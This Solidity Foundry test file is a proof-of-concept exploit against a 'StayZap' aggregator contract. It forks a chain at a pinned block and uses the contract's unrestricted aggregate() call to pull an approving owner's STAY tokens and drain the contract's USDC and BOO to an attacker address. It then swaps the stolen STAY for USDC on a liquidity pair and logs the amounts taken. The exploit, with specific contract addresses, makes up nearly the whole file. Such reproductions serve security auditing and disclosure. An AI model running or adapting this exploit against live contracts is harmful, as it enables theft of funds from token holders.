// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {Test, console2} from "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); function transferFrom(address,address,uint256) external returns(bool); function allowance(address,address) external view returns(uint256); }
interface IStayZap { struct Call { address target; bytes callData; } function aggregate(Call[] memory calls) external returns(uint256, bytes[] memory); }
interface IUniPair { function getReserves() external view returns(uint112,uint112,uint32); function swap(uint256,uint256,address,bytes calldata) external; }
contract StayZapFreshTest is Test {
    address constant ZAP = 0x6D44b4391a814b1F7cB285667e6a2DEba6c4a66d;
    address constant IMPL = 0x7ca9a3bD5bEFEC115B10C3CF18Cd4afF53683fb3;
    address constant OWNER = 0x8d775D8a6cDcC6318e1771bF9d6881eBCa2a88D0;
    address constant STAY = 0xA5365f2E77bCe1cb2D42F5c808012C01b1548d3C;
    address constant USDC = 0x04068DA6C83AFCFA0e13ba15A6696662335D5B75;
    address constant BOO = 0x841FAD6EAe12c286d1Fd18d1d525DFfA75C7EFFE;
    address constant PAIR = 0x1EE8C2B1388DaEbF1fD7808FCc3c12C8bBf16f51;
    address constant ATTACKER = address(0xA11CE);
    function setUp() public { vm.createSelectFork(vm.envString("FORK_URL"), 124560387); vm.deal(ATTACKER, 1 ether); }
    function test_exploit_fresh() public {
        vm.startPrank(ATTACKER);
        uint256 ownerStay = IERC20(STAY).balanceOf(OWNER);
        uint256 zapUsdc = IERC20(USDC).balanceOf(ZAP);
        uint256 zapBoo = IERC20(BOO).balanceOf(ZAP);
        console2.log("owner_stay_before", ownerStay);
        console2.log("zap_usdc_before", zapUsdc);
        console2.log("zap_boo_before", zapBoo);
        console2.log("allowance_owner_zap_stay", IERC20(STAY).allowance(OWNER, ZAP));
        console2.log("zap_is_impl_codehash_match", uint256(ZAP.codehash == IMPL.codehash ? 0 : 1)); // proxy runtime differs; log separately
        uint256 g0 = gasleft();
        IStayZap.Call[] memory calls = new IStayZap.Call[](3);
        calls[0] = IStayZap.Call(STAY, abi.encodeWithSignature("transferFrom(address,address,uint256)", OWNER, ATTACKER, ownerStay));
        calls[1] = IStayZap.Call(USDC, abi.encodeWithSignature("transfer(address,uint256)", ATTACKER, zapUsdc));
        calls[2] = IStayZap.Call(BOO, abi.encodeWithSignature("transfer(address,uint256)", ATTACKER, zapBoo));
        IStayZap(ZAP).aggregate(calls);
        require(IERC20(STAY).balanceOf(ATTACKER) == ownerStay, "stay pull fail");
        (uint112 r0, uint112 r1,) = IUniPair(PAIR).getReserves();
        IERC20(STAY).transfer(PAIR, ownerStay);
        uint256 out = uint256(r0) * (ownerStay * 997) / (uint256(r1) * 1000 + ownerStay * 997);
        IUniPair(PAIR).swap(out - 1, 0, ATTACKER, "");
        uint256 g1 = gasleft();
        console2.log("gas_attack_inner", g0 - g1);
        console2.log("usdc_after", IERC20(USDC).balanceOf(ATTACKER));
        console2.log("usdc_swap_out", out - 1);
        console2.log("boo_stolen", IERC20(BOO).balanceOf(ATTACKER));
        vm.stopPrank();
    }
    function test_negative_non_approver() public {
        // owner's STAY cannot be taken via aggregate by a token with no allowance: use a random holder with balance?
        // more direct: token with zero allowance -> transferFrom reverts; test calling STAY.transferFrom(owner) directly (not via zap) reverts
        vm.prank(ATTACKER);
        vm.expectRevert();
        IERC20(STAY).transferFrom(OWNER, ATTACKER, 1e18);
        // second approver has zero balance at fresh pin
        console2.log("second_approver_stay", IERC20(STAY).balanceOf(0x9651406C462Ab29B15AfC3BFDA75E8d0Bb644AF8));
    }
}
